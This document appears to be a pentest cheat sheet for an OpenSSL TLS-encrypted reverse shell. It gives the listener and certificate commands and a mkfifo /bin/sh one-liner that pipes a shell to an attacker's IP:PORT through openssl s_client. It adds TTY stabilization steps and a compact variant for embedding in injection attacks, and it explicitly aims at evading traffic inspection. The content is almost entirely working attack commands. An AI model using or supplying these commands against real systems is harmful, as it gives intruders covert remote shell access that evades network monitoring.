# OpenSSL Encrypted Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

For when traffic inspection is in play and you want the session wrapped in TLS so it does not read as a plaintext shell on the wire.

## Usage
Generate a certificate on your local box.

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes
```

Start the encrypted listener. This replaces the netcat listener.

```bash
openssl s_server -quiet -key key.pem -cert cert.pem -port PORT
```

Fill in your IP and port, then run the payload on the target.

```bash
mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect IP:PORT > /tmp/s; rm /tmp/s
```

## Stabilization
This lands as a raw `/bin/sh`, so upgrade it to an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable encrypted shell ready for enumeration and privilege escalation.

## Injection use

The TLS-wrapped carrier an injected reverse shell calls when you want the session off the wire as plaintext. Compact single line to embed:

```bash
mkfifo /tmp/s;/bin/sh -i</tmp/s 2>&1|openssl s_client -quiet -connect IP:PORT>/tmp/s;rm /tmp/s
```

Listen with:

```bash
openssl s_server -quiet -key key.pem -cert cert.pem -port PORT
```
